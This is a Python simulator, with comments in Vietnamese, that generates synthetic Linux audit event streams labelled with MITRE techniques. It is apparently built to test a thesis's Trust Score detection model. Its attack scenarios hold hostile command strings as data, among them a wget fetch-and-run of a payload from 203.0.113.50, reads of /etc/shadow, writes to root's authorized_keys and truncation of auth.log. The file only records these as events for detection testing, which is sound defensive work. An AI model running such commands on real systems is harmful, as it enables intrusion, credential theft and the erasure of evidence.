"""Bộ sinh luồng sự kiện tổng hợp (synthetic) cho mô phỏng và kiểm thử mô hình.

LƯU Ý KHOA HỌC: dữ liệu ở đây là MÔ PHỎNG, dùng để minh họa hành vi của mô hình
Trust Score (độ nhạy tham số, quỹ đạo theo thời gian). Số liệu thực nghiệm của luận văn
phải được đo trên hệ thống thật bằng các kịch bản trong experiments/attacks.

    python3 -m ztagent.sim --scenario webshell --out webshell.jsonl
Kịch bản: benign | webshell | insider | fileless | admin | all
"""
from __future__ import annotations

import argparse
import json
import random

UNSET = 0xFFFFFFFF
# Tên tài khoản cố định trong dữ liệu mô phỏng (không phụ thuộc /etc/passwd của máy chạy replay)
USERS = {0: "root", 33: "www-data", 1000: "admin", 1001: "alice", 1002: "dev", 65534: "nobody"}
O_RDONLY, O_WRONLY, O_RDWR, O_CREAT, O_TRUNC, O_APPEND = 0, 1, 2, 0o100, 0o1000, 0o2000


class Sim:
    def __init__(self, t0: float = 1_767_225_600.0, seed: int = 7):
        self.t = t0
        self.t0 = t0
        self.events: list = []
        self.procs: dict = {}
        self.next_pid = 2000
        self.rng = random.Random(seed)
        self.labels: list = []           # nhãn ground-truth: (ts, kịch_bản, kỹ_thuật)
        self._spawn(1, 0, "/usr/lib/systemd/systemd", "systemd", 0)

    # ------------------------------------------------------------------ nền tảng
    def _pid(self) -> int:
        self.next_pid += self.rng.randint(1, 7)
        return self.next_pid

    def advance(self, dt: float):
        self.t += dt

    def _base(self, typ: str, pid: int) -> dict:
        p = self.procs[pid]
        ev = {"type": typ, "ts": round(self.t, 6), "pid": pid, "tid": pid, "ppid": p["ppid"],
              "uid": p["uid"], "euid": p["euid"], "gid": p["uid"], "auid": p["auid"],
              "sessionid": p["ses"], "comm": p["comm"], "cgroup_id": 0,
              "user": USERS.get(p["uid"], str(p["uid"]))}
        if p["auid"] != UNSET:
            ev["auser"] = USERS.get(p["auid"], str(p["auid"]))
        return ev

    def _spawn(self, pid, ppid, exe, cmdline, uid, euid=None, auid=UNSET, ses=UNSET):
        comm = exe.rsplit("/", 1)[-1][:15]
        self.procs[pid] = {"ppid": ppid, "exe": exe, "comm": comm, "uid": uid,
                           "euid": uid if euid is None else euid, "auid": auid, "ses": ses}
        ev = self._base("exec", pid)
        ev.update({"exe": exe, "cmdline": cmdline,
                   "pcomm": self.procs.get(ppid, {}).get("comm", "")})
        self.events.append(ev)
        return pid

    def exec(self, ppid: int, exe: str, cmdline: str = "", uid=None, euid=None, auid=None,
             ses=None, dt: float = 0.2, pid: int | None = None, label: str | None = None) -> int:
        self.advance(dt)
        par = self.procs[ppid]
        uid = par["uid"] if uid is None else uid
        auid = par["auid"] if auid is None else auid
        ses = par["ses"] if ses is None else ses
        pid = pid or self._pid()
        self._spawn(pid, ppid, exe, cmdline or exe, uid, euid, auid, ses)
        if label:
            self.labels.append((self.t, label))
        return pid

    def _emit(self, typ, pid, dt, label=None, **kw):
        self.advance(dt)
        ev = self._base(typ, pid)
        ev.update(kw)
        self.events.append(ev)
        if label:
            self.labels.append((self.t, label))
        return ev

    def open(self, pid, path, flags=O_RDONLY, dt=0.05, label=None):
        return self._emit("open", pid, dt, label, path=path, flags=flags)

    def unlink(self, pid, path, dt=0.05, label=None):
        return self._emit("unlink", pid, dt, label, path=path)

    def rename(self, pid, old, new, dt=0.05, label=None):
        return self._emit("rename", pid, dt, label, path=new, path2=old)

    def chmod(self, pid, path, mode, dt=0.05, label=None):
        return self._emit("chmod", pid, dt, label, path=path, mode=mode, flags=mode)

    def connect(self, pid, daddr, dport, dt=0.05, label=None):
        return self._emit("connect", pid, dt, label, daddr=daddr, dport=dport,
                          sport=self.rng.randint(32768, 60999), family=10 if ":" in daddr else 2)

    def bind(self, pid, laddr, port, dt=0.05, label=None):
        return self._emit("bind", pid, dt, label, laddr=laddr, sport=port, family=2)

    def priv(self, pid, new_euid=0, in_exec=True, dt=0.01, label=None):
        p = self.procs[pid]
        ev = self._emit("priv", pid, dt, label, old_euid=p["euid"], new_euid=new_euid,
                        new_uid=new_euid, in_exec=in_exec)
        p["euid"] = new_euid
        return ev

    def module(self, pid, name, taints=0, dt=0.1, label=None):
        return self._emit("module", pid, dt, label, path=name, taints=taints, flags=taints)

    def ptrace(self, pid, target, req=16, dt=0.05, label=None):
        return self._emit("ptrace", pid, dt, label, target_pid=target, ptrace_req=req, flags=req)

    def memfd(self, pid, name, dt=0.05, label=None):
        return self._emit("memfd", pid, dt, label, path=name)

    def kill(self, pid, target, sig, dt=0.05, label=None):
        return self._emit("kill", pid, dt, label, target_pid=target, signal=sig, flags=sig)

    def iouring(self, pid, entries=64, dt=0.05, label=None):
        return self._emit("iouring", pid, dt, label, flags=0, sq_entries=entries)

    def exit(self, pid, dt=0.05):
        self.advance(dt)
        self.events.append({"type": "exit", "ts": round(self.t, 6), "pid": pid, "tid": pid})

    def run(self, ppid, exe, cmdline="", dt=0.3, **kw):
        """exec rồi exit ngay (lệnh ngắn)."""
        pid = self.exec(ppid, exe, cmdline, dt=dt, **kw)
        self.exit(pid, dt=0.05)
        return pid

    def sorted_events(self):
        return sorted(self.events, key=lambda e: e["ts"])

    def write(self, path: str):
        with open(path, "w", encoding="utf-8") as fh:
            for ev in self.sorted_events():
                fh.write(json.dumps(ev, ensure_ascii=False) + "\n")

    def write_labels(self, path: str):
        with open(path, "w", encoding="utf-8") as fh:
            for ts, lab in self.labels:
                fh.write(json.dumps({"ts": ts, "label": lab}, ensure_ascii=False) + "\n")


# ---------------------------------------------------------------------- hạ tầng nền
class Host:
    """Một máy chủ web điển hình: nginx + php-fpm + sshd + cron."""

    def __init__(self, sim: Sim):
        self.s = sim
        s = sim
        self.sshd = s.exec(1, "/usr/sbin/sshd", "sshd: /usr/sbin/sshd -D [listener]", uid=0, dt=1)
        self.cron = s.exec(1, "/usr/sbin/cron", "/usr/sbin/cron -f", uid=0)
        self.nginx = s.exec(1, "/usr/sbin/nginx", "nginx: master process /usr/sbin/nginx", uid=0)
        self.nginx_w = [s.exec(self.nginx, "/usr/sbin/nginx", "nginx: worker process", uid=33)
                        for _ in range(2)]
        self.fpm = s.exec(1, "/usr/sbin/php-fpm8.1", "php-fpm: master process (/etc/php/8.1/fpm/php-fpm.conf)", uid=0)
        self.fpm_w = [s.exec(self.fpm, "/usr/sbin/php-fpm8.1", "php-fpm: pool www", uid=33)
                      for _ in range(3)]
        for b in (self.nginx, self.fpm):
            s.bind(b, "0.0.0.0", 80 if b == self.nginx else 9000)
        self.admin_ses = 3

    # ---- tác vụ lặp lại bình thường
    def cron_job(self):
        s = self.s
        sh = s.exec(self.cron, "/bin/sh", "/bin/sh -c [ -x /usr/lib/php/sessionclean ] && /usr/lib/php/sessionclean", uid=0)
        s.run(sh, "/usr/lib/php/sessionclean", "/bin/sh -e /usr/lib/php/sessionclean")
        s.run(sh, "/usr/bin/find", "find /var/lib/php/sessions -cmin +24 -delete")
        s.exit(sh)

    def logrotate(self):
        s = self.s
        sh = s.exec(self.cron, "/bin/sh", "/bin/sh -c test -x /usr/sbin/anacron || run-parts /etc/cron.daily", uid=0)
        lr = s.exec(sh, "/usr/sbin/logrotate", "/usr/sbin/logrotate /etc/logrotate.conf")
        s.rename(lr, "/var/log/nginx/access.log", "/var/log/nginx/access.log.1")
        s.unlink(lr, "/var/log/nginx/access.log.14.gz")
        s.rename(lr, "/var/log/syslog", "/var/log/syslog.1")
        s.exit(lr)
        s.exit(sh)

    def web_backend_calls(self):
        s = self.s
        w = s.rng.choice(self.fpm_w)
        s.connect(w, "127.0.0.1", 3306)
        if s.rng.random() < 0.3:
            s.connect(w, "198.51.100.20", 443)     # gọi API thanh toán hợp lệ

    def admin_login(self, user="admin", uid=1000):
        s = self.s
        self.admin_ses += 1
        ses = self.admin_ses
        sess = s.exec(self.sshd, "/usr/lib/openssh/sshd-session", f"sshd-session: {user} [priv]",
                      uid=0, auid=uid, ses=ses)
        sh = s.exec(sess, "/usr/bin/bash", "-bash", uid=uid, euid=uid, auid=uid, ses=ses)
        return sess, sh

    def sudo(self, sh, exe, cmdline, dt=1.0):
        s = self.s
        sp = s.exec(sh, "/usr/bin/sudo", f"sudo {cmdline}", dt=dt)
        s.priv(sp, 0, in_exec=True)
        child = s.exec(sp, exe, cmdline, uid=0, euid=0)
        return sp, child


def benign(sim: Sim, host: Host, hours: float = 4.0):
    """Hoạt động bình thường: cron, logrotate, gọi API, phiên quản trị, cập nhật gói."""
    s = sim
    end = s.t + hours * 3600
    admin_done = upgrade_done = False
    while s.t < end:
        s.advance(s.rng.uniform(40, 80))
        host.web_backend_calls()
        if int((s.t - s.t0) / 600) != int((s.t - s.t0 - 60) / 600):
            host.cron_job()
        if not admin_done and s.t - s.t0 > 1800:
            admin_done = True
            sess, sh = host.admin_login()
            for c in ("ls -la /var/www", "cat /etc/nginx/nginx.conf", "df -h", "uptime"):
                exe = "/usr/bin/" + c.split()[0]
                s.run(sh, exe, c, dt=8)
            host.sudo(sh, "/usr/bin/systemctl", "systemctl status nginx", dt=20)
            s.run(sh, "/usr/bin/vim", "vim /var/www/html/index.php", dt=15)
            s.exit(sh, dt=300)
            s.exit(sess)
        if not upgrade_done and s.t - s.t0 > 2.5 * 3600:
            upgrade_done = True
            sess, sh = host.admin_login()
            sp, apt = host.sudo(sh, "/usr/bin/apt", "apt install -y sysstat", dt=5)
            s.connect(apt, "91.189.91.81", 80)
            dpkg = s.exec(apt, "/usr/bin/dpkg", "/usr/bin/dpkg --status-fd 23 --configure sysstat")
            s.open(dpkg, "/etc/cron.d/sysstat.dpkg-new", O_WRONLY | O_CREAT | O_TRUNC)
            s.rename(dpkg, "/etc/cron.d/sysstat.dpkg-new", "/etc/cron.d/sysstat")
            s.open(dpkg, "/lib/systemd/system/sysstat.service.dpkg-new", O_WRONLY | O_CREAT)
            post = s.exec(dpkg, "/bin/sh", "/bin/sh /var/lib/dpkg/info/sysstat.postinst configure")
            s.run(post, "/usr/bin/systemctl", "systemctl enable sysstat")
            s.exit(post)
            s.exit(dpkg)
            s.exit(sh, dt=60)
            s.exit(sess)
        if int((s.t - s.t0) / 3600) != int((s.t - s.t0 - 70) / 3600):
            host.logrotate()


def admin_maintenance(sim: Sim, host: Host):
    """Bảo trì hợp lệ nhưng 'ồn': nạp module, sửa sudoers bằng visudo, thêm tài khoản."""
    s = sim
    sess, sh = host.admin_login()
    for c in ("id", "uname -a", "hostname", "ip a", "ss -tlnp"):
        s.run(sh, "/usr/bin/" + c.split()[0], c, dt=6)
    sp, mp = host.sudo(sh, "/usr/sbin/modprobe", "modprobe dummy", dt=30)
    s.module(mp, "dummy")
    sp, vis = host.sudo(sh, "/usr/sbin/visudo", "visudo", dt=40)
    s.open(vis, "/etc/sudoers.tmp", O_WRONLY | O_CREAT)
    s.rename(vis, "/etc/sudoers.tmp", "/etc/sudoers", dt=20)
    sp, ua = host.sudo(sh, "/usr/sbin/useradd", "useradd -m bob", dt=60)
    s.open(ua, "/etc/passwd+", O_WRONLY | O_CREAT)
    s.rename(ua, "/etc/passwd+", "/etc/passwd")
    s.open(ua, "/home/bob/.bashrc", O_WRONLY | O_CREAT)
    s.exit(sh, dt=120)
    s.exit(sess)


def webshell_attack(sim: Sim, host: Host, spacing: float = 20.0):
    """Chuỗi tấn công qua web shell PHP: trinh sát -> tải mã độc -> C2 -> leo thang -> duy trì -> xóa dấu vết."""
    s = sim
    w = host.fpm_w[0]
    sh = s.exec(w, "/bin/sh", "sh -c id", dt=spacing, label="T1505.003")
    s.run(sh, "/usr/bin/id", "id", label="T1033")
    s.exit(sh)
    sh = s.exec(w, "/bin/sh", "sh -c uname -a; cat /etc/passwd; ps aux", dt=spacing)
    s.run(sh, "/usr/bin/uname", "uname -a", label="T1082")
    s.run(sh, "/usr/bin/cat", "cat /etc/passwd")
    s.run(sh, "/usr/bin/ps", "ps aux")
    s.run(sh, "/usr/bin/hostname", "hostname")
    s.exit(sh)
    sh = s.exec(w, "/bin/sh", "sh -c wget -q http://203.0.113.50/x -O /tmp/.x; chmod +x /tmp/.x; /tmp/.x", dt=spacing)
    wg = s.exec(sh, "/usr/bin/wget", "wget -q http://203.0.113.50/x -O /tmp/.x", label="T1105")
    s.connect(wg, "203.0.113.50", 80)
    s.exit(wg)
    s.run(sh, "/usr/bin/chmod", "chmod +x /tmp/.x")
    mal = s.exec(sh, "/tmp/.x", "/tmp/.x", label="T1204.002")
    s.connect(mal, "203.0.113.50", 4444, dt=2, label="T1571")
    s.priv(mal, 0, in_exec=False, dt=spacing, label="T1068")
    s.open(mal, "/etc/shadow", O_RDONLY, dt=spacing, label="T1003.008")
    s.open(mal, "/root/.ssh/authorized_keys", O_WRONLY | O_APPEND | O_CREAT, dt=spacing, label="T1098.004")
    s.open(mal, "/etc/cron.d/.update", O_WRONLY | O_CREAT, dt=spacing, label="T1053.003")
    s.open(mal, "/var/log/auth.log", O_WRONLY | O_TRUNC, dt=spacing, label="T1070.002")


def insider_low_slow(sim: Sim, host: Host, step_minutes: float = 10.0):
    """Người dùng nội bộ hành động chậm, mỗi bước rủi ro thấp/vừa (kiểm tra tính tích lũy)."""
    s = sim
    sess, sh = host.admin_login(user="alice", uid=1001)
    st = step_minutes * 60
    py = s.exec(sh, "/usr/bin/python3", "python3 sync.py", dt=60)
    s.connect(py, "192.0.2.77", 8081, label="T1571")
    s.exit(py)
    s.run(sh, "/usr/bin/crontab", "crontab -e", dt=st, label="T1053.003")
    vi = s.exec(sh, "/usr/bin/vim", "vim /home/alice/.bashrc", dt=st)
    s.open(vi, "/home/alice/.bashrc", O_WRONLY | O_TRUNC, label="T1546.004")
    s.exit(vi)
    py = s.exec(sh, "/usr/bin/python3", "python3 sync.py", dt=st)
    s.connect(py, "192.0.2.77", 8081, label="T1571")
    s.exit(py)
    gd = s.exec(sh, "/usr/bin/gdb", "gdb -p 4242", dt=st)
    s.ptrace(gd, 4242, label="T1055.008")
    s.exit(gd)
    py = s.exec(sh, "/usr/bin/python3", "python3 sync.py", dt=st)
    s.connect(py, "192.0.2.77", 8081, label="T1571")
    s.exit(py)
    s.exit(sh, dt=60)
    s.exit(sess)


def fileless_attack(sim: Sim, host: Host):
    """Mã độc không tệp: python nạp ELF vào memfd, thực thi, kết nối C2, ptrace vào sshd."""
    s = sim
    sess, sh = host.admin_login(user="dev", uid=1002)
    py = s.exec(sh, "/usr/bin/python3", "python3 -c import os,urllib.request ...", dt=30)
    s.connect(py, "203.0.113.66", 443, label="T1105")
    s.memfd(py, "kworker", label="T1620")
    s.exit(py)
    mf = s.exec(sh, "/proc/self/fd/3", "[kworker/0:2]", label="T1620")
    s.connect(mf, "203.0.113.66", 443, dt=5, label="T1071")
    s.ptrace(mf, host.sshd, dt=20, label="T1055.008")


SCENARIOS = {
    "benign": lambda s, h: benign(s, h, 4.0),
    "admin": lambda s, h: (benign(s, h, 1.0), admin_maintenance(s, h), benign(s, h, 2.0)),
    "webshell": lambda s, h: (benign(s, h, 1.5), webshell_attack(s, h), benign(s, h, 1.0)),
    "webshell_slow": lambda s, h: (benign(s, h, 1.5), webshell_attack(s, h, spacing=300.0),
                                   benign(s, h, 1.0)),
    "insider": lambda s, h: (benign(s, h, 1.5), insider_low_slow(s, h), benign(s, h, 1.5)),
    "fileless": lambda s, h: (benign(s, h, 1.5), fileless_attack(s, h), benign(s, h, 1.0)),
}


def build(name: str, seed: int = 7) -> Sim:
    s = Sim(seed=seed)
    h = Host(s)
    SCENARIOS[name](s, h)
    return s


def main(argv=None):
    p = argparse.ArgumentParser(description="Sinh luồng sự kiện tổng hợp (mô phỏng)")
    p.add_argument("--scenario", choices=list(SCENARIOS) + ["all"], default="all")
    p.add_argument("--out", default=".")
    p.add_argument("--seed", type=int, default=7)
    a = p.parse_args(argv)
    names = list(SCENARIOS) if a.scenario == "all" else [a.scenario]
    import os
    os.makedirs(a.out, exist_ok=True)
    for n in names:
        s = build(n, a.seed)
        s.write(os.path.join(a.out, f"{n}.jsonl"))
        s.write_labels(os.path.join(a.out, f"{n}.labels.jsonl"))
        print(f"{n}: {len(s.events)} sự kiện, {len(s.labels)} nhãn")


if __name__ == "__main__":
    main()
